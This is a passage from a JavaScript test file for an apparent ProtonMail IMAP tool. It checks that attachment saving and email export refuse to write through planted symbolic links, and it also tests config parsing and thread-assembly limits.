    const folder = join(downloads, attachmentDirName("INBOX::1"));
    await mkdir(downloads, { recursive: true });
    await mkdir(outside);
    const imap = bundles[0].imapService;
    const attachment = { id: "a1", filename: "report.pdf", content: Buffer.from("bytes") };
    imap.getParsedAttachment = async () => attachment;
    imap.getParsedMailDetail = async () => ({ parsed: await simpleParser(hostileSource()) });
    for (const target of [outside, join(base, "nowhere")]) {
      await rm(folder, { force: true });
      await symlink(target, folder);
      for (const format of ["eml", "html", "pdf"]) {
        const result = await call({ emailId: "INBOX::1", format });
        assert.match(result.text, /default save folder leads outside/, format);
      }
      await assert.rejects(imap.saveAttachment("INBOX::1", "a1"), /default save folder leads outside/);
      await assert.rejects(imap.saveAttachments({ emailId: "INBOX::1" }), /default save folder leads outside/);
    }
    assert.deepEqual(await readdir(outside), []);
    assert.equal(existsSync(join(base, "nowhere")), false);
    await rm(folder, { force: true });
    await imap.saveAttachment("INBOX::1", "a1");
    await imap.saveAttachment("INBOX::1", "a1");
    assert.equal((await readdir(folder)).length, 2, "a real folder still takes saves");
  }, { runtime: { pdfBrowser: process.execPath } });
});

test("without a download directory the default folder in the data directory is guarded the same way", { skip: process.platform === "win32" ? "symlinks need privileges" : false }, async () => {
  await withServer(async ({ bundles, root: base }) => {
    const imap = bundles[0].imapService;
    imap.getParsedAttachment = async () => ({ id: "a1", filename: "report.pdf", content: Buffer.from("bytes") });
    await imap.saveAttachment("INBOX::1", "a1");
    await imap.saveAttachment("INBOX::1", "a1");
    const attachments = join(base, "data0", "attachments");
    const outside = join(base, "outside");
    await mkdir(outside);
    await symlink(outside, join(attachments, attachmentDirName("INBOX::2")));
    await assert.rejects(imap.saveAttachment("INBOX::2", "a1"), /default save folder leads outside/);
    assert.deepEqual(await readdir(outside), []);
  }, { runtime: { allowFileDownloadDir: undefined } });
});

test("export_email never writes through a symbolic link planted at the destination", { skip: process.platform === "win32" ? "symlinks need privileges" : false }, async () => {
  await withServer(async ({ call, sources, downloads, root: base }) => {
    sources.set("INBOX::1", plainSource("x", "secret"));
    await mkdir(downloads, { recursive: true });
    for (const format of ["eml", "html"]) {
      const outside = join(base, `outside.${format}`);
      const target = join(downloads, `planted.${format}`);
      await symlink(outside, target);
      const result = await call({ emailId: "INBOX::1", format, outputPath: target });
      assert.equal(result.error, false, result.text);
      assert.equal(existsSync(outside), false, `${format}: nothing was written outside`);
      assert.ok((await lstat(target)).isFile(), `${format}: the link was replaced by the file`);
    }
  });
});

test("PROTONMAIL_PDF_BROWSER empty or left as the bundle's placeholder means unset", () => {
  const keys = ["PROTONMAIL_USERNAME", "PROTONMAIL_PASSWORD", "PROTONMAIL_PDF_BROWSER"];
  const previous = keys.map((key) => process.env[key]);
  try {
    process.env.PROTONMAIL_USERNAME = "owner@example.com";
    process.env.PROTONMAIL_PASSWORD = "x";
    for (const [value, expected] of [["", undefined], ["  ", undefined], ["${user_config.pdf_browser}", undefined], ["/opt/chrome", "/opt/chrome"]]) {
      process.env.PROTONMAIL_PDF_BROWSER = value;
      assert.equal(buildConfigFromEnv().runtime.pdfBrowser, expected, JSON.stringify(value));
    }
  } finally {
    keys.forEach((key, index) => {
      if (previous[index] === undefined) delete process.env[key];
      else process.env[key] = previous[index];
    });
  }
});

test("thread home lookups share the read limit and the requested body must fit", async () => {
  const requested = { parsed: { messageId: "<a@x>", text: "start" }, folders: ["All Mail"], virtual: true };
  const limits = { messages: 10, bytes: 10, reads: 2 };
  let reads = 0;
  const read = async () => ({ parsed: { text: String(++reads) }, folders: ["INBOX"] });
  async function* locate() {
    for (let i = 0; i < 5; i++) yield { folder: "INBOX", emailId: String(i), virtual: false };
  }
  await assemblePrintableThread("a", requested, [], read, { limits, locate });
  assert.equal(reads, 1);
  await assert.rejects(assemblePrintableThread("a", requested, [], read, { limits: { ...limits, bytes: 4 } }), /limit/);
});

test("only identical virtual copies are excluded alongside a Trash copy", async () => {
  const load = async (id) => ({ parsed: { messageId: "<shared@x>", text: id === "same" ? "bin" : id }, folders: [id] });
  const copies = [
    { emailId: "bin", folder: "Trash", virtual: false, excluded: "Trash" },
    { emailId: "same", folder: "All Mail", virtual: true },
    { emailId: "distinct", folder: "Labels/Work", virtual: true },
  ];
  const result = await assemblePrintableThread("a", { parsed: { text: "start" }, folders: ["INBOX"] }, [{ copies }], load);
  assert.deepEqual(result.messages.map((entry) => entry.parsed.text), ["distinct", "start"]);
});
